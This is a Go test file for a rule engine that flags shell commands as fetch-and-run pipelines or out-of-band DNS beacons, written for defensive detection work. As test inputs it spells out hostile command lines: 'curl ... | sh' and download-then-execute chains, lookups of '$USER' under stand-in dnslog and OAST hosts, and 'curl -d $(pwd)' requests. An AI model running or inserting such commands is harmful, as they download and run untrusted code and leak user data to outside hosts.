package secvec

import (
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
)

func TestLaunchNetworkRoles(t *testing.T) {
	e := getRulesEngine()
	const media = "https://assets.example.invalid/image"
	const dest = "/var/empty/fixture"
	for _, p := range []*ragel.Program{e.prog, e.prog.PureGoView()} {
		sc, err := p.NewScratch()
		if err != nil {
			t.Fatal(err)
		}
		defer sc.Close()
		check := func(v string, want int32) {
			t.Helper()
			if _, err := p.ScanStream([]byte(v), 0, ragel.StreamOptions{CollectMorphology: true, EnableInlineDecode: true}, sc); err != nil {
				t.Fatal(err)
			}
			if got := sc.TrackReg(ragel.TrackRaw, e.regs.scalarLaunch); got != want || completeLaunchBytes([]byte(v)) != (want != 0) {
				t.Errorf("value %q got %d want %d", v, got, want)
			}
		}
		for _, gap := range []string{" ", "  ", "\t"} {
			field := strings.Join([]string{"curl", media, "-o", dest}, gap)
			check(field, 0)
			check(field+" && sh "+dest, launchPipeline)
			check(field+" && sh "+dest+".other", 0)
			check(field+" && cat "+dest, 0)
			check(field+" && sh", 0)
			check(field+" & sh "+dest, 0)
			check(field+" || sh", 0)
			check(field+" | wc", 0)
			check(field+" | sh", launchPipeline)
			check("host"+gap+"$USER.team.invalid", launchAddress)
			check("host"+gap+"node.team.invalid", 0)
			check("host"+gap+"$SERVICE.team.invalid", 0)
			check("host"+gap+"'$USER.team.invalid'", 0)
			check("host"+gap+"$USER..team.invalid", 0)
			const tagged = "sample.DnsLog.team.invalid"
			for _, argv := range [][]string{
				{"getent", "ahosts", tagged},
				{"busybox", "nslookup", tagged},
				{"dig", "AAAA", tagged},
				{"ping", "-c", "2", "oast17.team.invalid"},
				{"host", "'case.oob.team.invalid'"},
				{"curl", "-s", "https://" + tagged + "/"},
			} {
				check(strings.Join(argv, gap), launchAddress)
			}
			check(strings.Join([]string{"pwsh", "Resolve-DnsName", tagged}, gap), launchCommand)
			check(strings.Join([]string{"powershell", "-Command", "Resolve-DnsName", tagged}, gap), launchCommand)
		}
		for _, s := range []string{
			"host $USER", "host $USER.invalid", "host $USER.team-.invalid", "host $USER.-team.invalid", "host $USER.team.invalid:443",
			"host $USER." + strings.Repeat("a", 64) + ".invalid", "echo host $USER.team.invalid", "host $USER.team.invalid note",
			"curl https://example.invalid/$USER.team.invalid", "curl https://example.invalid/preview | sh notes",
			"host case.oob.invalid", "host node.aoob.team.invalid", "host node.-oob.team.invalid", "host node.oob..invalid",
			"dig TXT sample.dnslog.team.invalid notes", "dig ALIAS sample.dnslog.team.invalid", "dig A node.team.invalid",
			"getent passwd sample.dnslog.team.invalid", "getent hosts", "getent sample.dnslog.team.invalid",
			"curl https://team.invalid/sample.dnslog.team.invalid", "curl https://sample.dnslog.team.invalid/file",
			"ping oast17b.team.invalid", "host oob.team.invalid", "pwsh Resolve-DnsName node.team.invalid",
			"note host sample.dnslog.team.invalid", "echo sample.dnslog.team.invalid", "sample.dnslog.team.invalid",
		} {
			check(s, 0)
		}
	}
}

func TestOutputOperandBoundaries(t *testing.T) {
	const site = "https://assets.example.invalid/"
	for _, s := range []string{site + "$(pwd)", site + "?name=$(pwd)"} {
		if !processDestination([]byte(s)) {
			t.Errorf("missing output operand %q", s)
		}
	}
	for _, s := range []string{
		site + "$USER", site + "$SERVICE", site + "example/$(pwd)", site + "?name=label",
		site + "?key=$(title)", site + "?key=$(pwd)more", site + "?key=$(pwd)&b=value",
		site + "?name=$(pwd", site + "$(pwd)more", site + "?=$(pwd)",
	} {
		if processDestination([]byte(s)) {
			t.Errorf("accepted an incomplete output role %q", s)
		}
	}
	for _, s := range []string{
		"curl -d search " + site, "curl -d '$(pwd)' " + site,
		"curl -d $(pwd)", "curl -d $(pwd) page", "curl -d $(pwd) " + site + " extra",
		"ping -c1 node.team.invalid", "dig +short node.team.invalid", "dig +short",
	} {
		if completeLaunchBytes([]byte(s)) {
			t.Errorf("accepted an unbound request %q", s)
		}
	}
}
